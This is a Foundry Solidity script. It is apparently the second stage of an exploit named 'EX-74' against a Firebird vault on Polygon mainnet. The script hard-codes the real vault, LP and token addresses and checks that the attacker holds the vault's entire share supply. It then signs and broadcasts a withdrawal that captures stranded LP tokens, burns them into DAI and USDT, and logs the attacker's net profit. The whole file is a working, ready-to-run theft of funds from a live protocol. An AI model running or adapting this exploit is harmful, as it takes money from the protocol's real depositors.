// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console2.sol";
import "../src/FirebirdInterfaces.sol";

/// @notice EX-74 Firebird empty-supply Vault capture — step 2 (EOA transactions).
/// @dev MUST be run in a strictly later block than Deposit.s.sol because VaultBase
///      records keccak256(tx.origin, block.number) and rejects same-block withdraw
///      ("REENTR MINT-BURN"). Reads PRIVATE_KEY from env only. Never broadcasts
///      unless CONFIRM_BROADCAST=YES_EX74 is set in the wrapper.
contract WithdrawScript is Script {
    address constant VAULT = 0x1d96B742F93CB0038ECb7Aa9643807CF2657Ce7e;
    address constant CATLP = 0x8432E5C41C5c9Fd2A4c0c7deF017eFB4F89c1327;
    address constant DAI   = 0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063;
    address constant USDT  = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;

    function run() external {
        require(block.chainid == 137, "EX74 ABORT: chain-id must be 137 (Polygon)");
        IFirebirdVault vault = IFirebirdVault(VAULT);
        require(vault.token() == CATLP, "EX74 ABORT: vault token changed");
        require(!vault.withdrawPaused(), "EX74 ABORT: withdraw paused");
        require(IVaultControllerMin(vault.controller()).withdrawalFee() == 0, "EX74 ABORT: controller fee");
        require(IVaultMasterMin(vault.getVaultMaster()).withdrawalProtectionFee() == 0, "EX74 ABORT: protection fee");

        bool preflightOnly = vm.envOr("EX74_PREFLIGHT_ONLY", false);
        if (preflightOnly) {
            console2.log("chainid", block.chainid);
            console2.log("block", block.number);
            console2.log("vault totalSupply", vault.totalSupply());
            console2.log("vault balance LP wei", vault.balance());
            console2.log("EX74_PREFLIGHT", "OK_READ_ONLY (requires stage deposit first for withdraw)");
            return;
        }

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        uint256 shares = IERC20Min(VAULT).balanceOf(attacker);
        require(shares > 0, "EX74 ABORT: no vault shares (run stage deposit first)");
        require(vault.totalSupply() == shares, "EX74 ABORT: supply != attacker shares");
        require(vault.balance() > 952142695782, "EX74 ABORT: vault balance not captured");

        uint256 startDai = IERC20Min(DAI).balanceOf(attacker);
        uint256 startUsdt = IERC20Min(USDT).balanceOf(attacker);

        vm.startBroadcast(pk);
        uint256 out = vault.withdraw(shares, 0);
        require(out > 952142695782, "EX74 ABORT: withdrawal did not capture stranded LP");
        uint256 lpBal = IERC20Min(CATLP).balanceOf(attacker);
        require(lpBal >= out, "EX74 ABORT: LP balance below withdrawal");
        require(IERC20Min(CATLP).transfer(CATLP, lpBal), "LP transfer failed");
        (uint256 dOut, uint256 uOut) = IUniV2Pair(CATLP).burn(attacker);
        require(dOut > 0 && uOut > 0, "EX74 ABORT: zero burn output");
        vm.stopBroadcast();

        uint256 endDai = IERC20Min(DAI).balanceOf(attacker);
        uint256 endUsdt = IERC20Min(USDT).balanceOf(attacker);
        console2.log("withdraw out LP wei", out);
        console2.log("DAI out wei", dOut);
        console2.log("USDT0 out units", uOut);
        console2.log("DAI net profit wei", endDai - startDai);
        console2.log("USDT0 net profit units", endUsdt - startUsdt);
    }
}
